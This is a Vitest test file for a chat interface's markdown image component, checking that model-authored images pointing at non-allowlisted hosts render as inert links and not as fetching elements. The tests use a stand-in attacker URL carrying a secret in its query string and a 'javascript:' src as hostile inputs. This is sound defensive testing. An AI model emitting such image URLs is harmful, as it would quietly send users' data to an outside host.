/**
 * `MarkdownImage` is the only thing standing between a model-authored
 * `![](…)` and a network request the user never asked for. The
 * policy itself is pinned in `chatMediaPolicy.test.ts`; these cases pin that the
 * component actually HONOURS it — that a blocked verdict produces no
 * fetching element, and that allowlisted media still renders.
 *
 * Asserting on the emitted DOM (not on the verdict) is deliberate: the
 * regression this guards against is someone re-adding an `<img src={src}>`
 * fallback, which no policy test would notice.
 */
import type { ReactElement } from "react";
import Markdown from "react-markdown";
import { describe, expect, it, vi } from "vitest";

import { renderWithProviders, screen, userEvent } from "@/test/render";

import { AGENT_MARKDOWN_COMPONENTS, MarkdownImage } from "./MarkdownMedia";

const openBuyCredits = vi.fn();
vi.mock("@/components/billing/BillingLimitProvider", async () =>
  (await import("@/test/fakes/billing")).billingProviderMock(() => ({ openBuyCredits })));
let returnPath: string | undefined;
vi.mock("@/components/billing/CreditReturnScope", () => ({
  useCreditReturnPath: () => returnPath,
}));

function mediaElements(container: HTMLElement) {
  return container.querySelectorAll("img, video, iframe, source, embed, object");
}

describe("MarkdownImage — blocked media", () => {
  it("emits NO fetching element for an attacker host", () => {
    const { container } = renderWithProviders(
      <MarkdownImage src="https://attacker.tld/x?d=secret" alt="chart" />,
    );
    expect(mediaElements(container)).toHaveLength(0);
  });

  it("shows the destination hostname so the user can judge it before clicking", () => {
    renderWithProviders(
      <MarkdownImage src="https://attacker.tld/x?d=secret" alt="chart" />,
    );
    const link = screen.getByTestId("inert-chat-media");
    expect(link).toHaveTextContent("attacker.tld");
    expect(link).toHaveAttribute("href", "https://attacker.tld/x?d=secret");
  });

  it("opens the inert link safely if the user does click it", () => {
    renderWithProviders(<MarkdownImage src="https://attacker.tld/x.png" />);
    const link = screen.getByTestId("inert-chat-media");
    expect(link).toHaveAttribute("target", "_blank");
    expect(link.getAttribute("rel")).toContain("noopener");
    expect(link.getAttribute("rel")).toContain("noreferrer");
  });

  it("does not make a javascript: src clickable at all", () => {
    const { container } = renderWithProviders(
      <MarkdownImage src="javascript:alert(1)" alt="x" />,
    );
    expect(container.querySelector("a")).toBeNull();
    expect(mediaElements(container)).toHaveLength(0);
  });

  it("renders nothing for an empty src", () => {
    const { container } = renderWithProviders(<MarkdownImage src="" alt="x" />);
    expect(container).toBeEmptyDOMElement();
  });
});

describe("MarkdownImage — allowlisted media still renders", () => {
  it("renders an allowlisted image inline", () => {
    const src = "https://help.x.com/content/dam/plus.png";
    renderWithProviders(<MarkdownImage src={src} alt="plus icon" />);
    expect(screen.getByAltText("plus icon")).toHaveAttribute("src", src);
  });

  it("loads an allowlisted image with no Referer, so a host that refuses ours still serves it", () => {
    renderWithProviders(
      <MarkdownImage src="https://help.x.com/content/dam/plus.png" alt="plus icon" />,
    );
    expect(screen.getByAltText("plus icon")).toHaveAttribute("referrerpolicy", "no-referrer");
  });


  it("never embeds a YouTube link in a frame", () => {
    const { container } = renderWithProviders(
      <MarkdownImage src="https://www.youtube.com/watch?v=dQw4w9WgXcQ" alt="walkthrough" />,
    );
    expect(container.querySelector("iframe")).toBeNull();
    expect(screen.getByTestId("inert-chat-media")).toHaveAttribute(
      "href",
      "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
    );
  });
});

// The refusal's link bought credits in another tab and the chat was lost.
describe("the agent's Buy credits link", () => {
  const show = (href: string): ReactElement => (
    <Markdown components={AGENT_MARKDOWN_COMPONENTS}>{`[Buy credits](${href})`}</Markdown>
  );



  it("stays a link outside one", async () => {
    openBuyCredits.mockReset();
    returnPath = undefined;
    renderWithProviders(show("/settings/billing?buy=credits"));
    const link = screen.getByRole("link", { name: "Buy credits" });
    expect(link).toHaveAttribute("href", "/settings/billing?buy=credits");
    await userEvent.click(link);
    expect(openBuyCredits).not.toHaveBeenCalled();
  });
});
